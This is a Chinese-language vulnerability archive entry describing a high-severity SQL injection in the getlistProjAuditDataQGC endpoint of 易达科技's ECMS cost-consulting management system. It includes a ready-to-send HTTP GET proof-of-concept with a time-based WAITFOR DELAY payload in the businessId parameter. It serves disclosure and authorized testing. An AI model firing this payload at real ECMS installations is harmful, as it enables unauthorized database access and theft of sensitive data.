---
title: 易达科技-ECMS getlistProjAuditDataQGC 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: ECMS
published: '2025-11-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10326.html
biupoc_url: https://poc.biu.life/ti/pH_BhmQRBQAnn3hr1kl0JV7-NxVHuzaQTIb21XmJZ48JMT3M3EUG3B8cmLo8oVKerhWOI13dvUnhigld2chzlE0Vy1Qy6selPrXrYFCmIcj0N3CGRXzU9aPI
references:
- https://www.ddpoc.com/DVB-2025-10326.html
- https://cn-sec.com/archives/4743564.html
- https://cn-sec.com/archives/4703316.html
- https://www.ddpoc.com/DVB-2025-10325.html
- https://cn-sec.com/archives/tag/getprojectbasedocdata
- https://www.gm7.org/archives/32778
---

# 易达科技-ECMS getlistProjAuditDataQGC 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pH_BhmQRBQAnn3hr1kl0JV7-NxVHuzaQTIb21XmJZ48JMT3M3EUG3B8cmLo8oVKerhWOI13dvUnhigld2chzlE0Vy1Qy6selPrXrYFCmIcj0N3CGRXzU9aPI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：ECMS
- **收录日期**：2025-11-10
- **PoC 状态**：Public

## 描述

易达科技的ECMS（工程造价咨询企业管理系统）是一款面向工程造价咨询企业的综合管理系统，它深度融合了行业最佳实践与前沿信息技术，旨在推动企业的数字化转型与全过程工程咨询业务的高效开展，易达科技-ECMSgetlistProjAuditDataQGC 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
GET /procedure/getlistProjAuditDataQGC.do?projAudit.isOut=1&businessId=1%27WAITFOR%20DELAY%20%270:0:0%27--&uesrId=1&costWorkId=1&flowId=1 HTTP/1.1
Host: 
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
```

独立文件：[`pocs/2025/2025_易达科技-ecms-getlistprojauditdataqgc-存在sql注入漏洞.http`](../../pocs/2025/2025_易达科技-ecms-getlistprojauditdataqgc-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10326.html
- https://cn-sec.com/archives/4743564.html
- https://cn-sec.com/archives/4703316.html
- https://www.ddpoc.com/DVB-2025-10325.html
- https://cn-sec.com/archives/tag/getprojectbasedocdata
- https://www.gm7.org/archives/32778
